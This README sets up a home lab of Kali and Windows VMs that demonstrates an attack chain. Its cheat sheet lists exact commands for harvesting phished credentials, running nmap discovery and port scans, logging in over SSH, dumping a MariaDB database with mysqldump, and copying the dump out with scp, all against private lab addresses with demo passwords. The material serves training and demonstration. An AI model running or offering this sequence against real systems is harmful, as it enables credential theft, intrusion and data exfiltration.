## Attacker Flow Diagram

![Actual Attacker Flow](./Actual%20attacker%20flow.png)

# Kali VM Lab Setup

This README provides instructions for setting up and using a lab environment with multiple Kali VMs, including starting services, verifying configurations, and a cheat sheet of exact commands for common operations.

## Starting Essential Services on Kali VMs

Run the following command to start Apache2, MariaDB, and SSH services (ignoring errors if already running):

```bash
sudo systemctl start apache2 mariadb ssh 2>/dev/null || true
```

## Starting MailHog

MailHog is used for capturing and viewing emails in the lab.

1. Stop any existing MailHog process:

   ```bash
   pkill MailHog 2>/dev/null || true
   ```

2. Start MailHog with SMTP bound to `0.0.0.0:1025` and Web UI on `0.0.0.0:8025`:

   ```bash
   nohup /usr/local/bin/MailHog \
     -smtp-bind-addr="0.0.0.0:1025" \
     -api-bind-addr="0.0.0.0:8025" \
     > /dev/null 2>&1 &
   ```

3. Verify MailHog is listening on the ports:

   ```bash
   ss -tulpn | grep -E '1025|8025'
   ```

## VM Configurations

The lab consists of the following VMs with their IPs and ready configurations:

| VM          | IP              | What's Ready                                                                 |
|-------------|-----------------|-----------------------------------------------------------------------------|
| WIN-EMP    | 192.168.14.138 | Domain user `employee1` / `Password123` & browser                           |
| KALI-ATTACK| 192.168.14.130 | Two-step phishing site at `/phish`, Apache running                          |
| KALI-PROD  | 192.168.14.134 | Benign Apache page (just for nmap demo)                                     |
| KALI-DB    | 192.168.14.135 | SSH enabled, Linux user `employee1` / `Password123`, MariaDB listening on `0.0.0.0` with `demo.users` (100 rows) |

## Exact Commands Summary (Cheat Sheet)

This table summarizes key commands to run in specific locations (e.g., windows or VMs):

| Where                | Command                                                                 |
|----------------------|-------------------------------------------------------------------------|
| KALI-ATTACK win 1   | `tail -f /var/www/html/phish/creds.txt`                                |
| WIN-EMP             | Browse to `http://192.168.14.130/phish` & log in                        |
| KALI-ATTACK win 2   | `nmap -sn 192.168.14.0/24`                                             |
|                     | `nmap -sS -p 22,80,3306 192.168.14.135`                                |
|                     | `ssh employee1@192.168.14.135` (pw `Password123`)                      |
| inside KALI-DB via SSH | `mysqldump -u root -pMySQLroot! demo > /tmp/leak.sql`                 |
|                       | `ls -lh /tmp/leak.sql / head /tmp/leak.sql`                           |
| KALI-ATTACK win 3   | `scp employee1@192.168.14.135:/tmp/leak.sql /tmp/leak.sql` (pw `Password123`) |
